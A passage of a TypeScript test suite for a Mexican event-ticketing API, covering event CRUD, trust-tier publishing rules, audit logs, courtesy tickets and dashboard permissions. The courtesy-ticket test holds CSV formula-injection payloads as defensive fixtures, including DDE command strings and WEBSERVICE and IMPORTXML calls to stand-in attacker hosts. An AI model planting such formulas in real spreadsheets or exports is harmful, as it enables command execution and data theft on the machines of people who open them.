/**
 * F1-010 (🟡 Tier Amarillo) — Suite de pruebas de Promoter Studio Core API
 * (`/api/v1/studio/orgs/:orgId/...`).
 * Ejecuta sobre `workerd` (`vitest-pool-workers`).
 */

import { apiErrorEnvelopeSchema, cents, generateUuidV7 } from "@eventos/ticketing-domain";
import { Hono } from "hono";
import { describe, expect, it } from "vitest";
import { TEST_UNBOUND_FETCHER } from "../../test-env-helpers";
import {
  InMemoryAuthStore,
  SESSION_COOKIE_NAME,
  createAuthService,
  issueSignedSession,
  type AuthAppEnv,
} from "../../auth";
import type { OrgRole } from "../../middleware/rbac";
import {
  TIER_2_OPEN_SALES_LIMIT_CENTS,
  createOnboardingStore,
  type OnboardingOrganizationRecord,
} from "./orgs-onboarding";
import {
  MAX_CSV_COURTESY_ROWS,
  createStudioEventsRoutes,
  createStudioEventsStore,
  parseCourtesiesCsv,
  type StudioAuditLogRecord,
  type StudioCourtesyRecord,
  type StudioEventDto,
  type StudioOrderDto,
  type StudioTierDto,
} from "./studio-events";

const STUDIO_ORIGIN = "https://studio.eventos.now";
const TEST_AUTH_SECRET = "test-only-studio-hmac-secret-32bytes-minimum-key";

function createTestEnv(): Env {
  return {
    ENVIRONMENT: "development",
    BETTER_AUTH_URL: "http://127.0.0.1:8787",
    TURNSTILE_ALLOWED_HOSTNAMES: "eventos.now,studio.eventos.now",
    EMAIL_FROM_TRANSACTIONAL: "tickets@eventos.now",
    WORKFLOWS_SVC: TEST_UNBOUND_FETCHER,
    REALTIME: TEST_UNBOUND_FETCHER,
  };
}

function createStudioHarness() {
  const authStore = new InMemoryAuthStore();
  const onboardingStore = createOnboardingStore();
  const studioStore = createStudioEventsStore({ seedDemoData: false });
  let nowMs = Date.parse("2026-12-10T18:00:00.000Z");

  const authService = createAuthService({
    store: authStore,
    authSecretOverride: TEST_AUTH_SECRET,
    environmentOverride: "production",
    now: () => nowMs,
  });

  const app = new Hono<AuthAppEnv>();
  app.use("*", async (c, next) => {
    c.set("requestId", generateUuidV7(nowMs));
    await next();
  });
  app.route(
    "/api/v1/studio",
    createStudioEventsRoutes({
      authService,
      onboardingStore,
      store: studioStore,
    }),
  );

  function seedOrg(opts: {
    slug: string;
    displayName: string;
    trustTier: "tier_1" | "tier_2" | "tier_3";
    withActiveGateway?: boolean;
  }): OnboardingOrganizationRecord {
    nowMs += 10;
    const id = generateUuidV7(nowMs);
    const iso = new Date(nowMs).toISOString();
    const org = onboardingStore.createOrganization({
      id,
      slug: opts.slug,
      displayName: opts.displayName,
      city: "cdmx",
      category: "musica",
      legalName: opts.trustTier === "tier_1" ? null : `${opts.displayName} S.A. de C.V.`,
      rfc: opts.trustTier === "tier_1" ? null : "SPM240115AB3",
      taxRegimeCode: opts.trustTier === "tier_1" ? null : "601",
      bio: null,
      supportWhatsapp: null,
      trustTier: opts.trustTier,
      kycStatus: opts.trustTier === "tier_1" ? "none" : "verified",
      kycProviderRef: opts.trustTier === "tier_1" ? null : "kyc_ok_01",
      openSalesLimitCents:
        opts.trustTier === "tier_2" ? TIER_2_OPEN_SALES_LIMIT_CENTS : 0n,
      defaultCurrency: "MXN",
      historyMetrics: {
        completedEventsCount: opts.trustTier === "tier_3" ? 4 : 0,
        checkinRateBps: opts.trustTier === "tier_3" ? 8500 : 0,
        disputeRateBps: 0,
      },
      createdAt: iso,
      updatedAt: iso,
    });

    authStore.upsertOrganization({
      id: org.id,
      slug: org.slug,
      displayName: org.displayName,
      trustTier: org.trustTier,
    });

    if (opts.withActiveGateway) {
      onboardingStore.upsertPaymentAccount({
        id: generateUuidV7(nowMs + 1),
        organizationId: org.id,
        provider: "stripe_connect",
        externalAccountId: `acct_test_${org.id.slice(0, 8)}`,
        oauthTokensEnc: null,
        chargesEnabled: true,
        payoutsEnabled: true,
        speiEnabled: true,
        country: "MX",
        defaultCurrency: "MXN",
        expiresAt: null,
        connectedAt: iso,
        updatedAt: iso,
      });
    }

    return org;
  }

  async function createSessionForOrgRole(opts: {
    email: string;
    orgId?: string;
    role?: OrgRole;
  }): Promise<{ userId: string; cookie: string }> {
    nowMs += 10;
    const userId = generateUuidV7(nowMs);
    const iso = new Date(nowMs).toISOString();
    const user = authStore.createUser({
      id: userId,
      email: opts.email,
      emailVerified: true,
      phoneE164: null,
      phoneVerified: false,
      fullName: `Operator ${opts.role ?? "none"}`,
      avatarUrl: null,
      isShadowGuest: false,
      locale: "es-MX",
      createdAt: iso,
      updatedAt: iso,
    });
    if (opts.orgId && opts.role) {
      authStore.upsertMembership({
        id: generateUuidV7(nowMs + 1),
        organizationId: opts.orgId,
        userId,
        role: opts.role,
        createdAt: iso,
      });
    }

    const cfg = authService.resolveConfig(createTestEnv());
    const issued = await issueSignedSession({
      store: authStore,
      config: {
        authSecret: cfg.authSecret ?? TEST_AUTH_SECRET,
        environment: cfg.environment,
        cookieDomain: cfg.cookieDomain,
        sessionTtlSeconds: cfg.sessionTtlSeconds,
      },
      user,
      authMethod: "email_otp",
      emailVerifiedAtAuth: true,
      stepUpVerified: true,
      nowMs,
      ipAddress: "203.0.113.10",
      userAgent: "vitest-studio",
    });

    const cookieMatch = issued.setCookieHeader.match(new RegExp(`${SESSION_COOKIE_NAME}=[^;]+`));
    return {
      userId,
      cookie: cookieMatch ? cookieMatch[0] : "",
    };
  }

  function request(
    path: string,
    init: {
      method?: string;
      cookie?: string;
      origin?: string | null;
      body?: unknown;
    } = {},
  ) {
    const method = init.method ?? "GET";
    const headers = new Headers();
    if (init.cookie) headers.set("Cookie", init.cookie);
    if (init.origin !== null && method !== "GET" && method !== "HEAD") {
      headers.set("Origin", init.origin ?? STUDIO_ORIGIN);
    }
    if (init.body !== undefined) {
      headers.set("Content-Type", "application/json");
    }
    const reqInit: RequestInit = {
      method,
      headers,
      ...(init.body !== undefined ? { body: JSON.stringify(init.body) } : {}),
    };
    return app.fetch(new Request(`https://api.eventos.now${path}`, reqInit), createTestEnv());
  }

  return {
    authStore,
    onboardingStore,
    studioStore,
    seedOrg,
    createSessionForOrgRole,
    request,
    advanceTime: (ms: number) => {
      nowMs += ms;
    },
  };
}

describe("F1-010 Promoter Studio Core API (CRUD, Trust Tiers, CSV anti-injection, KPIs, audit_logs, RBAC)", () => {
  it("creates, lists, and updates events/tiers in Cents BIGINT and rejects floats or reserved slugs", async () => {
    const h = createStudioHarness();
    const org = h.seedOrg({
      slug: "solaris-live",
      displayName: "Solaris Live",
      trustTier: "tier_2",
      withActiveGateway: true,
    });
    const owner = await h.createSessionForOrgRole({
      email: "owner@solaris.mx",
      orgId: org.id,
      role: "owner",
    });

    // Rechaza float en priceCents
    const floatRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Noche de Prueba",
        city: "cdmx",
        category: "musica",
        venueName: "Foro Norte",
        startsAt: "2026-12-20T21:00:00-06:00",
        tiers: [
          {
            name: "General",
            kind: "general",
            priceCents: 499.5,
            capacity: 100,
            autoAdvance: true,
            twoForOne: false,
          },
        ],
      },
    });
    expect(floatRes.status).toBe(400);
    expect(apiErrorEnvelopeSchema.safeParse(await floatRes.json()).success).toBe(true);

    // Rechaza slug reservado ("fees")
    const reservedRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Evento Reservado",
        slug: "fees",
        city: "cdmx",
        category: "musica",
        venueName: "Foro Norte",
        startsAt: "2026-12-20T21:00:00-06:00",
        tiers: [{ name: "Fase 1", kind: "general", priceCents: 0, capacity: 50 }],
      },
    });
    expect(reservedRes.status).toBe(400);

    // Creación válida con 2 fases (autoAdvance + twoForOne)
    const createRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Solaris Noche Analógica",
        slug: "solaris-noche-analogica",
        city: "cdmx",
        category: "musica",
        venueName: "Sala Roma Norte",
        startsAt: "2026-12-22T21:00:00-06:00",
        timezone: "America/Mexico_City",
        description: "Vinilo all night long.",
        tiers: [
          {
            name: "Fase 1 · Early Bird",
            kind: "general",
            priceCents: 35_000,
            capacity: 120,
            autoAdvance: true,
            twoForOne: true,
          },
          {
            name: "Fase 2 · Regular",
            kind: "general",
            priceCents: 50_000,
            capacity: 200,
            autoAdvance: true,
            twoForOne: false,
          },
        ],
      },
    });
    expect(createRes.status).toBe(201);
    expect(createRes.headers.get("cache-control")).toBe("private, no-store");
    const createdPayload = (await createRes.json()) as {
      event: StudioEventDto;
      auditLog: StudioAuditLogRecord;
    };
    expect(createdPayload.event.status).toBe("draft");
    expect(createdPayload.event.slug).toBe("solaris-noche-analogica");
    expect(createdPayload.event.tiers).toHaveLength(2);
    expect(createdPayload.event.tiers[0]?.priceCents).toBe(35_000);
    expect(createdPayload.event.tiers[0]?.twoForOne).toBe(true);
    expect(createdPayload.auditLog.action).toBe("event.created");

    // Slug duplicado -> 409 EVENT_SLUG_TAKEN
    const dupRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Otro Evento",
        slug: "solaris-noche-analogica",
        city: "cdmx",
        category: "musica",
        venueName: "Otro Foro",
        startsAt: "2026-12-23T21:00:00-06:00",
        tiers: [{ name: "General", kind: "general", priceCents: 0, capacity: 80 }],
      },
    });
    expect(dupRes.status).toBe(409);

    // PATCH no puede saltar /publish
    const bypassRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${createdPayload.event.id}`,
      {
        method: "PATCH",
        cookie: owner.cookie,
        body: { status: "published" },
      },
    );
    expect(bypassRes.status).toBe(400);
    const bypassErr = (await bypassRes.json()) as { error: { code: string } };
    expect(bypassErr.error.code).toBe("USE_PUBLISH_ENDPOINT");

    // PATCH válido actualiza título y venue
    const patchRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${createdPayload.event.id}`,
      {
        method: "PATCH",
        cookie: owner.cookie,
        body: { title: "Solaris Noche Analógica · Edición Invierno" },
      },
    );
    expect(patchRes.status).toBe(200);
    const patched = (await patchRes.json()) as { event: StudioEventDto };
    expect(patched.event.title).toContain("Edición Invierno");

    // GET listado filtrable
    const listRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events?status=draft&q=invierno`,
      { cookie: owner.cookie },
    );
    expect(listRes.status).toBe(200);
    const listData = (await listRes.json()) as { events: StudioEventDto[]; total: number };
    expect(listData.total).toBe(1);
    expect(listData.events[0]?.id).toBe(createdPayload.event.id);
  });

  it("enforces Trust Tiers on POST /publish: Tier 1 publishes free 200, rejects paid 403 TIER_PAYMENTS_LOCKED and blocks post-publish bypass", async () => {
    const h = createStudioHarness();
    const tier1Org = h.seedOrg({
      slug: "colectivo-tier1",
      displayName: "Colectivo Tier 1",
      trustTier: "tier_1",
      withActiveGateway: false,
    });
    const tier2Org = h.seedOrg({
      slug: "productora-tier2",
      displayName: "Productora Tier 2",
      trustTier: "tier_2",
      withActiveGateway: true,
    });

    const owner1 = await h.createSessionForOrgRole({
      email: "owner1@colectivo.mx",
      orgId: tier1Org.id,
      role: "owner",
    });
    const owner2 = await h.createSessionForOrgRole({
      email: "owner2@productora.mx",
      orgId: tier2Org.id,
      role: "owner",
    });

    // 1) Tier 1 crea y publica evento gratuito (<= 500 registros) -> 200
    const freeEventRes = await h.request(`/api/v1/studio/orgs/${tier1Org.id}/events`, {
      method: "POST",
      cookie: owner1.cookie,
      body: {
        title: "Showcase Gratuito Roma",
        city: "cdmx",
        category: "musica",
        venueName: "Patio Roma",
        startsAt: "2026-12-21T19:00:00-06:00",
        tiers: [{ name: "RSVP Gratis", kind: "general", priceCents: 0, capacity: 250 }],
      },
    });
    const freeEvent = ((await freeEventRes.json()) as { event: StudioEventDto }).event;

    const pubFreeRes = await h.request(
      `/api/v1/studio/orgs/${tier1Org.id}/events/${freeEvent.id}/publish`,
      { method: "POST", cookie: owner1.cookie },
    );
    expect(pubFreeRes.status).toBe(200);
    const pubFreeBody = (await pubFreeRes.json()) as {
      event: StudioEventDto;
      trustTier: string;
      mode: string;
    };
    expect(pubFreeBody.event.status).toBe("published");
    expect(pubFreeBody.trustTier).toBe("tier_1");
    expect(pubFreeBody.mode).toBe("free");

    // Anti-bypass: Tier 1 intenta subir el precio de la fase de un evento ya publicado -> 403 TIER_PAYMENTS_LOCKED
    const bypassTierRes = await h.request(
      `/api/v1/studio/orgs/${tier1Org.id}/events/${freeEvent.id}/tiers/${freeEvent.tiers[0]!.id}`,
      {
        method: "PATCH",
        cookie: owner1.cookie,
        body: { priceCents: 25_000 },
      },
    );
    expect(bypassTierRes.status).toBe(403);
    const bypassBody = (await bypassTierRes.json()) as { error: { code: string } };
    expect(bypassBody.error.code).toBe("TIER_PAYMENTS_LOCKED");

    // 2) Tier 1 intenta publicar evento pagado -> 403 TIER_PAYMENTS_LOCKED
    const paidTier1Res = await h.request(`/api/v1/studio/orgs/${tier1Org.id}/events`, {
      method: "POST",
      cookie: owner1.cookie,
      body: {
        title: "Fiesta Pagada Bloqueada",
        city: "cdmx",
        category: "musica",
        venueName: "Club Sur",
        startsAt: "2026-12-24T22:00:00-06:00",
        tiers: [{ name: "Preventa", kind: "general", priceCents: 45_000, capacity: 200 }],
      },
    });
    const paidTier1Event = ((await paidTier1Res.json()) as { event: StudioEventDto }).event;

    const blockedPublishRes = await h.request(
      `/api/v1/studio/orgs/${tier1Org.id}/events/${paidTier1Event.id}/publish`,
      { method: "POST", cookie: owner1.cookie },
    );
    expect(blockedPublishRes.status).toBe(403);
    const blockedJson = await blockedPublishRes.json();
    expect(apiErrorEnvelopeSchema.safeParse(blockedJson).success).toBe(true);
    expect((blockedJson as { error: { code: string } }).error.code).toBe("TIER_PAYMENTS_LOCKED");

    // 3) Tier 2 con KYC + Stripe Connect publica evento pagado -> 200
    const paidTier2Res = await h.request(`/api/v1/studio/orgs/${tier2Org.id}/events`, {
      method: "POST",
      cookie: owner2.cookie,
      body: {
        title: "Festival Electrónica CDMX",
        city: "cdmx",
        category: "festivales",
        venueName: "Parque Bicentenario",
        startsAt: "2026-12-27T17:00:00-06:00",
        tiers: [{ name: "Fase 1", kind: "general", priceCents: 80_000, capacity: 150 }],
      },
    });
    const paidTier2Event = ((await paidTier2Res.json()) as { event: StudioEventDto }).event;

    const okPublishRes = await h.request(
      `/api/v1/studio/orgs/${tier2Org.id}/events/${paidTier2Event.id}/publish`,
      { method: "POST", cookie: owner2.cookie },
    );
    expect(okPublishRes.status).toBe(200);
    const okPublishBody = (await okPublishRes.json()) as { mode: string; trustTier: string };
    expect(okPublishBody.mode).toBe("paid");
    expect(okPublishBody.trustTier).toBe("tier_2");
  });

  it("writes verified audit_logs entries when mutating tier price/capacity (tier.price_updated / tier.updated)", async () => {
    const h = createStudioHarness();
    const org = h.seedOrg({
      slug: "auditoria-fases",
      displayName: "Auditoría Fases",
      trustTier: "tier_2",
      withActiveGateway: true,
    });
    const owner = await h.createSessionForOrgRole({
      email: "admin@auditoria.mx",
      orgId: org.id,
      role: "admin",
    });

    const createRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Sesión Privada Polanco",
        city: "cdmx",
        category: "musica",
        venueName: "Terraza Polanco",
        startsAt: "2026-12-28T20:00:00-06:00",
        tiers: [{ name: "Early Bird", kind: "general", priceCents: 40_000, capacity: 100 }],
      },
    });
    const ev = ((await createRes.json()) as { event: StudioEventDto }).event;
    const tierId = ev.tiers[0]!.id;

    // 1. Mutación de precio: 40_000 -> 55_000 centavos
    const pricePatchRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/tiers/${tierId}`,
      {
        method: "PATCH",
        cookie: owner.cookie,
        body: { priceCents: 55_000, capacity: 120 },
      },
    );
    expect(pricePatchRes.status).toBe(200);
    const pricePatchBody = (await pricePatchRes.json()) as {
      tier: StudioTierDto;
      auditLog: StudioAuditLogRecord;
    };
    expect(pricePatchBody.tier.priceCents).toBe(55_000);
    expect(pricePatchBody.tier.capacity).toBe(120);
    expect(pricePatchBody.auditLog.action).toBe("tier.price_updated");
    expect(pricePatchBody.auditLog.orgId).toBe(org.id);
    expect(pricePatchBody.auditLog.actorUserId).toBe(owner.userId);
    expect(pricePatchBody.auditLog.entityId).toBe(tierId);
    expect(pricePatchBody.auditLog.before?.priceCents).toBe(40_000);
    expect(pricePatchBody.auditLog.after?.priceCents).toBe(55_000);
    expect(pricePatchBody.auditLog.occurredAt).toBeTruthy();

    // 2. Mutación sin cambio de precio (solo twoForOne) -> tier.updated
    const flagPatchRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/tiers/${tierId}`,
      {
        method: "PATCH",
        cookie: owner.cookie,
        body: { twoForOne: true },
      },
    );
    expect(flagPatchRes.status).toBe(200);
    const flagBody = (await flagPatchRes.json()) as { auditLog: StudioAuditLogRecord };
    expect(flagBody.auditLog.action).toBe("tier.updated");

    // Verificar en GET /audit-logs y en authStore.listAuditLogs()
    const logsRes = await h.request(`/api/v1/studio/orgs/${org.id}/audit-logs?entityId=${tierId}`, {
      cookie: owner.cookie,
    });
    expect(logsRes.status).toBe(200);
    const logsBody = (await logsRes.json()) as { auditLogs: StudioAuditLogRecord[] };
    expect(logsBody.auditLogs.map((l) => l.action)).toEqual([
      "tier.updated",
      "tier.price_updated",
    ]);
    expect(h.authStore.listAuditLogs().some((l) => l.action === "tier.price_updated")).toBe(true);
  });

  it("issues single and CSV batch courtesies, rejects CSV-Injection and >500 rows, respects capacity, and omits raw emails from audit_logs", async () => {
    const h = createStudioHarness();
    const org = h.seedOrg({
      slug: "cortesias-org",
      displayName: "Cortesías Org",
      trustTier: "tier_2",
      withActiveGateway: true,
    });
    const promoter = await h.createSessionForOrgRole({
      email: "rpmanager@cortesias.mx",
      orgId: org.id,
      role: "promoter_manager",
    });
    const owner = await h.createSessionForOrgRole({
      email: "owner@cortesias.mx",
      orgId: org.id,
      role: "owner",
    });

    const createRes = await h.request(`/api/v1/studio/orgs/${org.id}/events`, {
      method: "POST",
      cookie: owner.cookie,
      body: {
        title: "Noche de Invitados",
        city: "guadalajara",
        category: "musica",
        venueName: "Casa Americana",
        startsAt: "2026-12-29T21:00:00-06:00",
        tiers: [
          { name: "Lista VIP", kind: "cortesia", priceCents: 0, capacity: 10 },
        ],
      },
    });
    const ev = ((await createRes.json()) as { event: StudioEventDto }).event;
    const tierId = ev.tiers[0]!.id;

    // 1. Cortesía individual por promoter_manager -> 201 + audit_logs sin email crudo
    const singleRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`,
      {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "single",
          recipientName: "Sofía Velasco",
          recipientEmail: "sofia.velasco@prensa.mx",
          tierId,
          quantity: 2,
          note: "Prensa acreditada",
        },
      },
    );
    expect(singleRes.status).toBe(201);
    const singleBody = (await singleRes.json()) as {
      issuedCount: number;
      courtesies: StudioCourtesyRecord[];
      auditLog: StudioAuditLogRecord;
    };
    expect(singleBody.issuedCount).toBe(2);
    expect(singleBody.courtesies[0]?.serialCodes).toHaveLength(2);
    expect(singleBody.auditLog.action).toBe("courtesy.issued");
    expect(JSON.stringify(singleBody.auditLog)).not.toContain("sofia.velasco@prensa.mx");

    // 2. Lote CSV válido (con encabezado, comillas y CRLF) -> 201 (3 + 2 = 5 boletos, total 7/10)
    const csvValid = [
      "recipientName,recipientEmail,tierId,quantity",
      `"López, Mariana",mariana@agencia.mx,${tierId},3`,
      `Diego Herrera,diego@disquera.mx,${tierId},2`,
    ].join("\r\n");

    const csvRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`,
      {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "csv_batch",
          csv: csvValid,
        },
      },
    );
    expect(csvRes.status).toBe(201);
    const csvBody = (await csvRes.json()) as {
      recipientsCount: number;
      issuedCount: number;
      auditLog: StudioAuditLogRecord;
    };
    expect(csvBody.recipientsCount).toBe(2);
    expect(csvBody.issuedCount).toBe(5);
    expect(csvBody.auditLog.action).toBe("courtesy.csv_batch_issued");
    const serializedAudit = JSON.stringify(csvBody.auditLog);
    expect(serializedAudit).not.toContain("mariana@agencia.mx");
    expect(serializedAudit).not.toContain("diego@disquera.mx");

    // 3. Defensa anti CSV-Injection: todos los prefijos peligrosos (=, +, -, @, \t, \r, \n+fórmula, BOM \uFEFF, espacio NBSP) rechazados
    const maliciousPayloads = [
      `=CMD|' /C calc'!A0,bad1@evil.mx,${tierId},1`,
      `+2+3,bad2@evil.mx,${tierId},1`,
      `-1+1,bad3@evil.mx,${tierId},1`,
      `@SUM(A1:A2),bad4@evil.mx,${tierId},1`,
      `\t=1+1,bad5@evil.mx,${tierId},1`,
      `"\r=HYPERLINK(1)",bad6@evil.mx,${tierId},1`,
      ` =IMPORTXML("http://evil"),bad7@evil.mx,${tierId},1`,
      `"\n=CMD|' /C calc'!A0",bad8@evil.mx,${tierId},1`,
      `"\uFEFF=1+1",bad9@evil.mx,${tierId},1`,
      `"\u00A0+2+3",bad10@evil.mx,${tierId},1`,
    ];

    for (const badRow of maliciousPayloads) {
      const injRes = await h.request(
        `/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`,
        {
          method: "POST",
          cookie: promoter.cookie,
          body: {
            mode: "csv_batch",
            csv: `recipientName,recipientEmail,tierId,quantity\n${badRow}`,
          },
        },
      );
      expect(injRes.status).toBe(400);
      const injJson = (await injRes.json()) as { error: { code: string } };
      expect(injJson.error.code).toBe("CSV_INJECTION_DETECTED");
    }

    // También bloquea CSV-Injection en emisión individual
    const singleInjRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`,
      {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "single",
          recipientName: "=WEBSERVICE(\"https://attacker.example\")",
          recipientEmail: "atacante@example.com",
          tierId,
          quantity: 1,
        },
      },
    );
    expect(singleInjRes.status).toBe(400);
    expect(((await singleInjRes.json()) as { error: { code: string } }).error.code).toBe(
      "CSV_INJECTION_DETECTED",
    );

    // 4. Exceso de capacidad en lote CSV -> 409 INSUFFICIENT_TIER_CAPACITY atómico (quedan 3, se piden 4)
    const overCapRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`,
      {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "csv_batch",
          csv: `Ana Uno,uno@test.mx,${tierId},2\nAna Dos,dos@test.mx,${tierId},2`,
        },
      },
    );
    expect(overCapRes.status).toBe(409);
    expect(((await overCapRes.json()) as { error: { code: string } }).error.code).toBe(
      "INSUFFICIENT_TIER_CAPACITY",
    );

    // 4b. Carrera concurrente TOCTOU en POST /courtesies: quedan exactamente 3 lugares, dos requests simultáneos piden 2 cada uno -> solo uno 201 y el otro 409
    const [raceResA, raceResB] = await Promise.all([
      h.request(`/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`, {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "single",
          recipientName: "Carrera Uno",
          recipientEmail: "race1@test.mx",
          tierId,
          quantity: 2,
        },
      }),
      h.request(`/api/v1/studio/orgs/${org.id}/events/${ev.id}/courtesies`, {
        method: "POST",
        cookie: promoter.cookie,
        body: {
          mode: "single",
          recipientName: "Carrera Dos",
          recipientEmail: "race2@test.mx",
          tierId,
          quantity: 2,
        },
      }),
    ]);
    const raceStatuses = [raceResA.status, raceResB.status].sort((a, b) => a - b);
    expect(raceStatuses).toEqual([201, 409]);

    // 5. Tope > 500 filas en CSV -> 400 CSV_ROW_LIMIT_EXCEEDED
    const lines501 = Array.from(
      { length: MAX_CSV_COURTESY_ROWS + 1 },
      (_, idx) => `Invitado ${idx + 1},guest${idx + 1}@example.mx,${tierId},1`,
    ).join("\n");
    const parsedOverLimit = parseCourtesiesCsv(lines501);
    expect(parsedOverLimit.ok).toBe(false);
    if (!parsedOverLimit.ok) {
      expect(parsedOverLimit.code).toBe("CSV_ROW_LIMIT_EXCEEDED");
    }

    // Capacidad total emitida = 7 + 2 = 9 (jamás supera 10); reducir capacidad debajo de 9 -> 409 CAPACITY_BELOW_ISSUED
    const shrinkRes = await h.request(
      `/api/v1/studio/orgs/${org.id}/events/${ev.id}/tiers/${tierId}`,
      {
        method: "PATCH",
        cookie: owner.cookie,
        body: { capacity: 8 },
      },
    );
    expect(shrinkRes.status).toBe(409);
    expect(((await shrinkRes.json()) as { error: { code: string } }).error.code).toBe(
      "CAPACITY_BELOW_ISSUED",
    );
  });

  it("aggregates dashboard KPIs in integer Cents, filters orders by eventId/status/rpCode, and enforces cross-tenant RBAC + CSRF", async () => {
    const h = createStudioHarness();
    const orgA = h.seedOrg({
      slug: "org-alfa",
      displayName: "Org Alfa",
      trustTier: "tier_2",
      withActiveGateway: true,
    });
    const orgB = h.seedOrg({
      slug: "org-beta",
      displayName: "Org Beta",
      trustTier: "tier_2",
      withActiveGateway: true,
    });

    const ownerA = await h.createSessionForOrgRole({
      email: "owner@alfa.mx",
      orgId: orgA.id,
      role: "owner",
    });
    const promoterA = await h.createSessionForOrgRole({
      email: "promoter@alfa.mx",
      orgId: orgA.id,
      role: "promoter_manager",
    });
    const ownerB = await h.createSessionForOrgRole({
      email: "owner@beta.mx",
      orgId: orgB.id,
      role: "owner",
    });

    // Crear y publicar evento en orgA
    const evRes = await h.request(`/api/v1/studio/orgs/${orgA.id}/events`, {
      method: "POST",
      cookie: ownerA.cookie,
      body: {
        title: "Alfa Live QRO",
        city: "queretaro",
        category: "musica",
        venueName: "Foro Alfa",
        startsAt: "2026-12-30T20:00:00-06:00",
        tiers: [{ name: "General", kind: "general", priceCents: 100_000, capacity: 100 }],
      },
    });
    const evA = ((await evRes.json()) as { event: StudioEventDto }).event;
    await h.request(`/api/v1/studio/orgs/${orgA.id}/events/${evA.id}/publish`, {
      method: "POST",
      cookie: ownerA.cookie,
    });

    // Sembrar órdenes en orgA (1 pagada con RP, 1 pagada directa, 1 reembolsada) y 1 en orgB
    h.studioStore.recordOrder({
      id: generateUuidV7(),
      orderCode: "EV-ALFA-001",
      organizationId: orgA.id,
      eventId: evA.id,
      eventTitle: evA.title,
      buyerDisplayName: "Lucía Paredes",
      buyerEmailMasked: "l***@correo.mx",
      status: "paid",
      method: "spei",
      ticketsCount: 2,
      grossCents: cents(200_000),
      organizerNetCents: cents(200_000),
      rpCode: "valeria-qro",
      rpCommissionCents: cents(20_000),
      createdAt: "2026-12-10T18:10:00.000Z",
    });
    h.studioStore.recordOrder({
      id: generateUuidV7(),
      orderCode: "EV-ALFA-002",
      organizationId: orgA.id,
      eventId: evA.id,
      eventTitle: evA.title,
      buyerDisplayName: "Jorge Salinas",
      buyerEmailMasked: "j***@correo.mx",
      status: "paid",
      method: "card",
      ticketsCount: 1,
      grossCents: cents(100_000),
      organizerNetCents: cents(95_000),
      rpCode: null,
      rpCommissionCents: cents(0),
      createdAt: "2026-12-10T18:15:00.000Z",
    });
    h.studioStore.recordOrder({
      id: generateUuidV7(),
      orderCode: "EV-ALFA-003",
      organizationId: orgA.id,
      eventId: evA.id,
      eventTitle: evA.title,
      buyerDisplayName: "Cliente Cancelado",
      buyerEmailMasked: "c***@correo.mx",
      status: "refunded",
      method: "card",
      ticketsCount: 1,
      grossCents: cents(100_000),
      organizerNetCents: cents(100_000),
      rpCode: "valeria-qro",
      rpCommissionCents: cents(0),
      createdAt: "2026-12-10T18:20:00.000Z",
    });
    h.studioStore.recordOrder({
      id: generateUuidV7(),
      orderCode: "EV-BETA-999",
      organizationId: orgB.id,
      eventId: generateUuidV7(),
      eventTitle: "Evento Secreto Beta",
      buyerDisplayName: "Externo Beta",
      buyerEmailMasked: "e***@beta.mx",
      status: "paid",
      method: "spei",
      ticketsCount: 5,
      grossCents: cents(999_900),
      organizerNetCents: cents(999_900),
      rpCode: "beta-rp",
      rpCommissionCents: cents(50_000),
      createdAt: "2026-12-10T18:25:00.000Z",
    });

    // Dashboard KPIs exactos para orgA (excluye refunded y excluye orgB)
    const dashRes = await h.request(`/api/v1/studio/orgs/${orgA.id}/dashboard`, {
      cookie: ownerA.cookie,
    });
    expect(dashRes.status).toBe(200);
    const dash = (await dashRes.json()) as {
      kpis: {
        grossSalesCents: number;
        organizerNetCents: number;
        ticketsSold: number;
        courtesiesIssued: number;
        activeEventsCount: number;
        rpAttributedCents: number;
      };
      recentAuditLogs: StudioAuditLogRecord[];
    };
    expect(dash.kpis.grossSalesCents).toBe(300_000);
    expect(dash.kpis.organizerNetCents).toBe(295_000);
    expect(dash.kpis.ticketsSold).toBe(3);
    expect(dash.kpis.activeEventsCount).toBe(1);
    expect(dash.kpis.rpAttributedCents).toBe(200_000);
    expect(dash.recentAuditLogs.length).toBeGreaterThanOrEqual(2);

    // Roles sin `orders:read` (ej. promoter_manager) NO reciben KPIs financieros ni audit_logs en /dashboard
    const promoterDashRes = await h.request(`/api/v1/studio/orgs/${orgA.id}/dashboard`, {
      cookie: promoterA.cookie,
    });
    expect(promoterDashRes.status).toBe(200);
    const promoterDash = (await promoterDashRes.json()) as {
      kpis: {
        grossSalesCents: number | null;
        organizerNetCents: number | null;
        ticketsSold: number;
        activeEventsCount: number;
        rpAttributedCents: number | null;
        rpCommissionCents: number | null;
      };
      recentAuditLogs: StudioAuditLogRecord[];
    };
    expect(promoterDash.kpis.grossSalesCents).toBeNull();
    expect(promoterDash.kpis.organizerNetCents).toBeNull();
    expect(promoterDash.kpis.rpAttributedCents).toBeNull();
    expect(promoterDash.kpis.rpCommissionCents).toBeNull();
    expect(promoterDash.kpis.activeEventsCount).toBe(1);
    expect(promoterDash.recentAuditLogs).toEqual([]);

